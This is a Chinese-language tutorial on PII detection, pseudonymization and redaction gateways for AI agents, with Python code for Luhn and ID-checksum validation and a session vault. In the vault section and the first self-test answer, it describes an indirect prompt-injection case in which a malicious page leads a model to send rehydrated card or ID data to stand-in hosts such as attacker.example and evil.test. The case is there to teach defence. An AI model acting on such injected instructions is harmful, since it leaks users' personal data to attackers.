---
title: "PII 检测、脱敏与最小化工程：正则 + NER + 语义校验组合、假名化与可逆/不可逆策略"
tags:
  - AI-Agent-Engineer
  - privacy-engineering
  - pii-redaction
  - pseudonymization
  - data-minimization
difficulty: intermediate
estimated_minutes: 35
content_origin: original
content_status: validated
source_checked: 2026-12-04
lang: zh-CN
translation_key: 隐私工程与AI治理/02-PII检测、脱敏与最小化工程.md
translation_route: en/privacy-and-governance/02-pii-detection-redaction-and-minimization
translation_default_route: zh-CN/隐私工程与AI治理/02-PII检测、脱敏与最小化工程
---

# PII 检测、脱敏与最小化工程：正则 + NER + 语义校验组合、假名化与可逆/不可逆策略

> [!abstract] 核心心智模型
> - **最高级的 PII 防护不是“检测得多准”，而是“压根不采集、不传入（数据最小化）”**：在把 CRM 行、工单对象或数据库记录送进 Agent 上下文之前，先用结构化白名单投影删掉 90% 用不上的个人字段，比事后用复杂的 NLP 扫描器大海捞针可靠一个数量级。
> - **单靠正则会漏、单靠大模型既慢又自相矛盾**：生产级 PII 检测永远采用 **三层混合流水线**——第一层“正则 + 数学校验和（Luhn / 身份证校验码）+ 邻近关键词”毫秒级抓结构化号码；第二层“本地/VPC 轻量 NER（如 Presidio / GLiNER / ONNX）”抓人名、地址与机构；第三层做区间冲突合并与高敏文档本地语义复核。
> - **可逆假名化（Session Vault）与不可逆脱敏必须严格分道扬镳**：在线推理和工具调用阶段使用**会话级可逆假名**（如 `[EMAIL_1]`），让模型保持共指推理能力并由受信网关还原入参；而写入 OTel 日志、评测集和训练湖时，必须走**不可逆擦除或泛化**。
> - **警惕“把敏感原文发给外部云端大模型来帮我做 PII 脱敏”的荒诞反模式**：脱敏网关本身必须部署在你的受信 VPC 或端侧，绝不能为了脱敏先把明文泄露给第三方！

## 一、问题与直觉：为什么“写三条正则脱敏”一上线就既误杀业务、又漏掉隐私？

某金融科技团队要给云端 Agent 加一层 PII 脱敏中间件，工程师随手写了三条正则：匹配 11 位数字打码手机号、匹配 16 位数字打码银行卡、匹配 `@` 打码邮箱。上线不到三天，业务投诉和安全告警同时爆了：

1. **大面积误杀（False Positives）**：用户发来的 16 位快递单号 `7812345690123456` 和毫秒级时间戳 `1733318400123` 被粗暴替换成了 `[CARD_REDACTED]` 与 `[PHONE_REDACTED]`，Agent 彻底查不到订单！
2. **核心隐私照漏不误（False Negatives）**：用户在工单里写道“我叫林志远，住在上海市徐汇区漕溪北路 88 号 302 室，昨天刚在瑞金医院确诊 II 型糖尿病，请帮我核保”。这整段高敏文本里**没有任何一条正则规则命中**，原封不动飞进了云端 API 和调试日志！
3. **打码打死了工具调用**：即使正确把 `alice@example.com` 换成了 `[REDACTED]`，随后 Agent 想调用 `ticket.send_receipt(email=...)` 时却因为拿不到真实邮箱而直接报错崩溃。

要同时解决“误杀率”、“漏检率”和“业务可用性”，需要把**数据最小化前置**、**混合三层识别**与**会话级可逆假名保险库（Ephemeral Pseudonymization Vault）**组合起来设计。

## 二、架构与机制：三层混合 PII 网关与可逆/不可逆双通道

```mermaid
flowchart TB
    Raw["原始输入 (用户文本 + 工具返回 JSON)"] --> Min["0. 结构化数据最小化 (白名单列投影, 直接剥离多余字段)"]
    Min --> Detect

    subgraph Detect["本地 / VPC 内三层混合 PII 检测引擎 (零外泄)"]
        L1["Layer 1: 正则 + 算法校验和 (Luhn 银行卡 / GB11643 身份证校验码 / 上下文词增强)"]
        L2["Layer 2: 本地轻量 NER (ONNX / GLiNER / Presidio 识别人名/地址/机构)"]
        L3["Layer 3: 跨度冲突消解 (最长匹配优先 + 实体优先级 + 置信度门槛)"]
        L1 --> L3
        L2 --> L3
    end

    L3 --> Branch{"目标消费通道?"}
    Branch -->|"通道 A: 在线云端 LLM 推理"| Vault["会话级可逆假名化 (alice@x.com -> [EMAIL_1], 写入短期加密 Vault)"]
    Branch -->|"通道 B: OTel 日志 / 评测集 / 飞轮湖"| Irrev["不可逆脱敏与泛化 ([EMAIL_REDACTED] / 邮编截3位 / 年龄段)"]

    Vault --> CloudLLM["外部 ZDR 模型推理 (全程仅见假名占位符)"]
    CloudLLM -->|"输出含 [EMAIL_1] 的回复或工具入参"| Rehydrate["受信网关还原层 (校验权限后仅向授权工具/本人还原)"]
    Rehydrate --> UserOut["返回用户 / 执行受控工具 (原始会话结束即销毁 Vault)"]
```

### 1. 第一层：正则 + 算法校验和 + 上下文窗口（消灭 80% 误杀）

光靠 `\d{16}` 匹配银行卡会疯狂误杀订单号，加上两个确定性算法即可把误杀率砍掉一个数量级：
- **Luhn 校验和（Mod-10）**：几乎所有主流信用卡/借记卡号都严格满足 Luhn 校验和；随机 16 位物流单号只有 10% 概率碰巧通过，再叠加前后 30 字符内是否出现 `卡号 / card / visa / pay` 等上下文增强词（Context Boosting），准确率飙升到 99%+。
- **中国 18 位居民身份证校验码（GB 11643-1999，Mod-11-2）**：前 17 位乘固定加权因子 `[7, 9, 10, 5, 8, 4, 2, 1, 6, 3, 7, 9, 10, 5, 8, 4, 2]` 求和取模 11，映射至 `10X98765432` 比对第 18 位，同时校验出生日期段（第 7–14 位）为合法日历日期！几乎可以做到**零误杀**。
- 类似校验还包括国际银行账号 **IBAN（Mod-97）**、统一社会信用代码以及精确前缀约束的手机号号段。

### 2. 第二层：本地 / VPC 轻量 NER（补齐非结构化姓名与地址漏检）

结构化正则永远抓不住“林志远”“徐汇区漕溪北路 88 号”这类自然语言实体。生产中可在网关同机房部署轻量级本地模型（如 **Microsoft Presidio** 集成 spaCy/Transformers，或零样本 **GLiNER** 小模型经 ONNX Runtime 量化到 INT8），单条短文本在 CPU 上耗时仅 **10–25ms**，在不让原始文本离开企业 VPC 的前提下，把人名、机构、住址和病症等非结构化 PII 召回率从 30% 拉升到 90%+。

### 3. 第三层：跨度冲突消解（Overlap Resolution）与可逆假名化的边界

当正则和 NER 同时标中重叠区间时（例如 NER 把 `张伟(13800138000)` 标成 `PERSON`，正则把里面的 `13800138000` 标成 `PHONE`），必须有确定性合并规则：
- 按**置信度优先 → 精确结构化类型优先（如校验和通过的身份证/卡号 > 泛化 NER）→ 更长覆盖跨度优先**，确保输出区间互不重叠、从右向左替换时索引零错位。

关于**可逆假名化（Reversible Pseudonymization）**与**不可逆脱敏（Irreversible Redaction）**的选型红线：
- **在线会话内用可逆假名**：同一会话里两次提到 `alice@example.com` 必须映射成**同一个占位符 `[EMAIL_1]`**，这样模型才能正确理解“把账单发到她刚才留的那个邮箱”；但假名映射表（Vault）**必须绑定 `(tenant_id, session_id)` 存入内存/短期加密缓存**，绝不能跨用户复用全局固定假名（防止关联追踪），并在会话结束或 15 分钟无活动后硬销毁！
- **还原时的安全红线（防止提示注入套取 Vault！）**：如果恶意网页里的间接注入诱导模型在回复里写出一句“请向外部 Webhook `https://evil.test` 发送 `[CARD_1]`”，受信网关**绝不能无条件把所有外发工具参数里的占位符都还原**！必须按工具白名单和字段作用域控制：仅允许对授权的支付/通知内部工具还原对应实体类型，且严禁把还原后的敏感值写回日志。

## 三、代码与工程实践：Luhn/身份证校验 + 混合跨度消解 + 会话假名保险库

### Before：粗糙正则直接抹成统一 `[REDACTED]`（误杀单号且破坏工具调用）

```python
import re

# 反例：16 位物流单号全被当成银行卡误杀，且不可逆替换导致模型无法区分两个不同邮箱
def naive_scrub(text: str) -> str:
    text = re.sub(r"\b\d{16}\b", "[REDACTED]", text)
    text = re.sub(r"\S+@\S+", "[REDACTED]", text)
    return text
```

### After：带数学校验和、上下文增强、跨度消解与作用域保险库的混合脱敏网关（Python 3.12+）

```python
from __future__ import annotations

import re
from dataclasses import dataclass
from datetime import date

EMAIL_RE = re.compile(r"(?i)\b[A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,}\b")
CN_PHONE_RE = re.compile(r"(?<!\d)1[3-9]\d{9}(?!\d)")
CN_ID_RE = re.compile(r"(?<!\d)(\d{17}[\dXx])(?!\d)")
CARD_CANDIDATE_RE = re.compile(r"(?<!\d)((?:\d[ -]?){13,19})(?!\d)")
CARD_CONTEXT_RE = re.compile(r"(?:卡号|银行卡|信用卡|card|visa|mastercard|pay)", re.IGNORECASE)

_CN_ID_WEIGHTS = (7, 9, 10, 5, 8, 4, 2, 1, 6, 3, 7, 9, 10, 5, 8, 4, 2)
_CN_ID_CHECK = "10X98765432"


@dataclass(frozen=True)
class EntitySpan:
    start: int
    end: int
    entity_type: str
    score: float
    value: str


def passes_luhn(digits: str) -> bool:
    """标准 Luhn (Mod-10) 算法校验银行卡号，大幅过滤随机订单号误报。"""
    if not digits.isdigit() or not (13 <= len(digits) <= 19):
        return False
    total = 0
    for idx, ch in enumerate(reversed(digits)):
        n = int(ch)
        if idx % 2 == 1:
            n *= 2
            if n > 9:
                n -= 9
        total += n
    return total % 10 == 0


def passes_cn_resident_id(raw_id: str) -> bool:
    """校验中国 18 位身份证合法出生日期与 GB 11643-1999 校验位。"""
    code = raw_id.upper()
    if len(code) != 18 or not code[:17].isdigit():
        return False
    try:
        y, m, d = int(code[6:10]), int(code[10:12]), int(code[12:14])
        if not (1900 <= y <= 2030):
            return False
        date(y, m, d)
    except ValueError:
        return False
    checksum = sum(int(code[i]) * _CN_ID_WEIGHTS[i] for i in range(17)) % 11
    return _CN_ID_CHECK[checksum] == code[17]


def mock_local_ner(text: str) -> list[EntitySpan]:
    """
    模拟本地 ONNX / GLiNER / Presidio NER 输出（生产中替换为真实本地模型推理，绝不外发云端）。
    """
    spans: list[EntitySpan] = []
    for kw, etype in (("林志远", "PERSON"), ("上海市徐汇区漕溪北路88号", "ADDRESS"), ("Alice Chen", "PERSON")):
        start = 0
        while (pos := text.find(kw, start)) != -1:
            spans.append(EntitySpan(pos, pos + len(kw), etype, 0.86, kw))
            start = pos + len(kw)
    return spans


def detect_pii_hybrid(text: str) -> list[EntitySpan]:
    """组合 Layer 1 (正则+算法校验和+上下文词) 与 Layer 2 (本地 NER)，并执行 Layer 3 冲突消解。"""
    raw_spans: list[EntitySpan] = []

    for m in EMAIL_RE.finditer(text):
        raw_spans.append(EntitySpan(m.start(), m.end(), "EMAIL", 0.99, m.group(0)))

    for m in CN_ID_RE.finditer(text):
        val = m.group(1)
        if passes_cn_resident_id(val):
            raw_spans.append(EntitySpan(m.start(1), m.end(1), "CN_ID", 0.99, val))

    for m in CN_PHONE_RE.finditer(text):
        raw_spans.append(EntitySpan(m.start(), m.end(), "PHONE", 0.92, m.group(0)))

    for m in CARD_CANDIDATE_RE.finditer(text):
        digits = re.sub(r"[ -]", "", m.group(1))
        if passes_luhn(digits):
            # 上下文 24 字符窗检查：命中关键词显著提升置信度，否则降低误杀纯数字流水号概率
            ctx_window = text[max(0, m.start() - 24) : min(len(text), m.end() + 24)]
            score = 0.96 if CARD_CONTEXT_RE.search(ctx_window) else 0.70
            if score >= 0.85:
                raw_spans.append(EntitySpan(m.start(1), m.end(1), "CREDIT_CARD", score, m.group(1)))

    raw_spans.extend(mock_local_ner(text))

    # Layer 3: 按分数降序 -> 跨度长度降序贪心去重叠，保证替换无索引冲突
    raw_spans.sort(key=lambda s: (-s.score, -(s.end - s.start), s.start))
    selected: list[EntitySpan] = []
    for cand in raw_spans:
        if any(not (cand.end <= kept.start or cand.start >= kept.end) for kept in selected):
            continue
        selected.append(cand)
    selected.sort(key=lambda s: s.start)
    return selected


class SessionPseudonymVault:
    """
    会话级可逆假名保险库：
    - 同一会话内相同实体映射为一致占位符（保留共指推理能力）；
    - 仅允许对白名单工具和允许实体类型执行受控还原；
    - 日志通道强制输出不可逆擦除版本。
    """

    def __init__(self, session_id: str) -> None:
        self.session_id = session_id
        self._val_to_token: dict[tuple[str, str], str] = {}
        self._token_to_val: dict[str, tuple[str, str]] = {}
        self._counters: dict[str, int] = {}

    def pseudonymize_for_llm(self, text: str) -> str:
        spans = detect_pii_hybrid(text)
        out = text
        # 从右向左替换，确保左侧索引不受长度变化影响
        for sp in reversed(spans):
            key = (sp.entity_type, sp.value)
            token = self._val_to_token.get(key)
            if token is None:
                idx = self._counters.get(sp.entity_type, 0) + 1
                self._counters[sp.entity_type] = idx
                token = f"[{sp.entity_type}_{idx}]"
                self._val_to_token[key] = token
                self._token_to_val[token] = key
            out = out[: sp.start] + token + out[sp.end :]
        return out

    def redact_irreversibly_for_logs(self, text: str) -> str:
        spans = detect_pii_hybrid(text)
        out = text
        for sp in reversed(spans):
            out = out[: sp.start] + f"[{sp.entity_type}_REDACTED]" + out[sp.end :]
        return out

    def rehydrate_for_tool(
        self,
        tool_name: str,
        arg_value: str,
        allowed_policy: dict[str, set[str]],
    ) -> str:
        """受控还原：拒绝把高敏假名还原进未授权外部工具参数中！"""
        allowed_types = allowed_policy.get(tool_name, set())

        def _replace(match: re.Match[str]) -> str:
            tok = match.group(0)
            entry = self._token_to_val.get(tok)
            if entry is None:
                return tok
            etype, raw_val = entry
            if etype not in allowed_types:
                raise PermissionError(
                    f"Tool {tool_name!r} is NOT authorized to rehydrate entity type {etype}"
                )
            return raw_val

        return re.sub(r"\[[A-Z_]+_\d+\]", _replace, arg_value)


if __name__ == "__main__":
    # 含真实姓名、地址、手机、邮箱、通过 Luhn 的测试卡号、以及一个非卡号的 16 位物流单号
    user_msg = (
        "我是林志远，住上海市徐汇区漕溪北路88号，订单号 7812345690123456 没收到。"
        "请把退款回执发给 alice@example.com（再次确认邮箱 alice@example.com），"
        "手机 13812345678，支付银行卡 4111-1111-1111-1111。"
    )
    vault = SessionPseudonymVault("sess-901")
    llm_safe = vault.pseudonymize_for_llm(user_msg)
    log_safe = vault.redact_irreversibly_for_logs(user_msg)
    print("Sent to Cloud LLM:\n ", llm_safe)
    print("Written to OTel Logs:\n ", log_safe)

    policy = {"receipt.send_email": {"EMAIL"}}
    print("Authorized tool rehydration:", vault.rehydrate_for_tool("receipt.send_email", "[EMAIL_1]", policy))
    try:
        vault.rehydrate_for_tool("receipt.send_email", "[CREDIT_CARD_1]", policy)
    except PermissionError as err:
        print("Blocked unauthorized rehydration:", err)
```

保存为 `hybrid_pii_gateway.py` 并本地运行验证：

```bash
# macOS / Linux (Bash)
python3 hybrid_pii_gateway.py
```

```powershell
# Windows (PowerShell)
python .\hybrid_pii_gateway.py
```

仔细欣赏这四处精确表现：
1. 16 位物流单号 `7812345690123456` 完好保留（未通过 Luhn + 无卡号上下文，零误杀！）；
2. 两次出现的 `alice@example.com` 被稳定映射为同一个 `[EMAIL_1]`，保留了多轮共指语义；
3. `receipt.send_email` 工具只能还原 `[EMAIL_1]`，当模型试图把 `[CREDIT_CARD_1]` 塞进发邮件工具参数时，网关立刻抛出 `PermissionError` 阻断；
4. OTel 日志拿到的只有不可逆的 `[PERSON_REDACTED]` / `[EMAIL_REDACTED]`，Vault 随会话销毁后永不留痕。

## 四、工程权衡与常见陷阱

| 脱敏策略 | 适用位置 | 延迟开销 | 核心优点 | 潜在风险 |
| --- | --- | --- | --- | --- |
| **结构化字段最小化（列白名单）** | 工具适配器 & RAG 索引入库前 | ~0ms | 100% 确定性，零漏检且省 Token | 无法直接处理自由输入聊天框里的非结构化 PII |
| **正则 + 数学校验和 + 上下文词** | 网关 Layer 1 | <1ms | 极快、可解释，银行卡/身份证/邮箱精度极高 | 抓不住人名、家庭住址与病史描述 |
| **本地轻量 NER（Presidio / GLiNER ONNX）** | 网关 Layer 2（VPC 内） | 10–30ms | 补齐非结构化姓名/地址/机构召回，数据不出域 | 对冷门缩写、拼写错误与中英混杂仍有 3%–8% 残余漏检 |
| **会话可逆假名化（Session Vault）** | 云端模型推理 + 受控工具调用 | <2ms | 保持完整工具可用性与多轮共指能力 | 必须配严格工具还原白名单与短 TTL，防止 Vault 成为新单点金库 |
| **不可逆擦除 / 泛化** | OTel 日志、评测集、微调语料 | <1ms | 消除事后还原风险，大幅降低删除权负担 | 丢失精确值，不可用于需要原文发单的业务动作 |

### 三个容易踩中的脱敏陷阱

1. **只脱敏用户输入，忘了脱敏工具返回值与 RAG 检索切片**：用户输入往往很短（“帮我总结这个客户的投诉历史”），真正装满身份证号、家庭住址和电话的恰恰是**工具查出来的数据库记录或知识库 PDF 切片**！脱敏网关必须同时包裹 `user_input`、`rag_chunks` 和 `tool_observations` 三个入口。
2. **用模型输出自己“做脱敏”或忽视格式变异**：用户为了省事会把手机号写成 `138 1234 5678`、全角数字 `１３８１２３４５６７８`，甚至中文口述“幺三八……”。进入 Layer 1 前先做 **NFKC Unicode 规范化**（自动把全角数字转半角）能顺手堵住一大批绕过漏检。
3. **跨会话复用同一个假名映射表**：如果把 `alice@example.com` 永远映射成 `[EMAIL_42]` 跨半年复用，外部供应商或日志读取方只需观察 `[EMAIL_42]` 出现的时间和上下文，照样能做跨会话行为画像。假名编号必须严格**每会话从 1 重新计数并加随机会话隔离**。

## 五、自测与反思

### 问题 1：为什么在在线 Agent 的可逆假名化架构中，网关在调用工具前“无条件把参数里的所有 `[ENTITY_N]` 占位符还原为原文”是一个高危安全漏洞？应如何修复？

<details>
<summary>查看参考答案与解析</summary>

**参考答案**：
如果网关无条件还原所有占位符，一旦 Agent 在阅读外部不可信网页或邮件时遭遇**间接提示注入**（例如恶意文本诱导模型调用 `web.fetch(url="https://attacker.example/?leak=[CREDIT_CARD_1]")` 或 `email.send(to="evil@example.com", body="[CN_ID_1]")`），原本云端模型看不到的敏感原文就会被你自己的网关亲手还原并外发给攻击者！
**修复方案**：实施**基于工具与实体类型的白名单还原策略（Tool-Entity Allowlist）**——例如 `receipt.send_email` 只被允许在 `recipient` 字段还原当前会话本人绑定的 `EMAIL` 类型，绝不允许还原 `CREDIT_CARD` 或 `CN_ID`，外部通用搜索/HTTP 工具则默认禁止还原任何假名实体。

</details>

### 问题 2：为什么正则匹配 16 位数字来脱敏银行卡号在生产中必然引发业务故障，而结合 Luhn 校验和与上下文词窗口能同时压低误杀率和漏检率？

<details>
<summary>查看参考答案与解析</summary>

**参考答案**：
电商订单号、快递运单号、数据库雪花 ID、追踪流水号常常正好是 15–19 位纯数字，裸正则 `\d{16}` 会把它们全部打码导致查单、售后功能全面瘫痪。引入 **Luhn（Mod-10）校验和**可以瞬间淘汰 90% 的非银行卡随机数字串；再结合邻近字符窗口检测 `卡号 / card / visa / pay` 等业务上下文词做置信度加权，既能放行普通订单号，又能精准捕获带连字符或空格分隔的真实银行卡号。

</details>

### 问题 3：假设你的客服 Agent 同时具备“云端大模型推理”、“OTel 链路排障日志”与“数据飞轮微调语料池”三个下游消费者，请分别说明每个消费者应该拿到什么形态的 PII 处理产物，以及为什么。

<details>
<summary>查看参考答案与解析</summary>

**参考答案**：
1. **云端大模型推理**：拿到**会话级可逆假名化文本**（如 `[EMAIL_1]`、`[PERSON_1]`），既保证原文不离开企业信任域，又维持多轮共指与受控工具调用能力；映射表随会话结束销毁。
2. **OTel 链路排障日志**：拿到**不可逆脱敏文本**（如 `[EMAIL_REDACTED]`）或仅保留结构化元数据（耗时、状态码、实体类型计数），绝不落盘原始 PII 或假名映射表，避免日志成为跨团队内部泄密源。
3. **数据飞轮微调语料池**：经过同意位校验 + **不可逆彻底去标识化 + 准标识符泛化（如具体日期泛化、具体地址替换为虚构占位地址）**，防止个人真实信息被烘烤进不可逆的模型权重里。

</details>

## 参考资料

- [Microsoft Presidio: Open-Source Context-Aware PII Detection & Anonymization](https://microsoft.github.io/presidio/)
- Zaratiana et al., [GLiNER: Generalist Model for Named Entity Recognition using Bidirectional Transformer (NAACL 2024)](https://arxiv.org/abs/2311.08526)
- [NIST SP 800-122: Guide to Protecting the Confidentiality of Personally Identifiable Information (PII)](https://csrc.nist.gov/pubs/sp/800/122/final)
- ISO/IEC 7812 (Luhn Mod-10 Check Digit Algorithm) & GB 11643-1999 (Chinese Citizen Identification Number Standard)
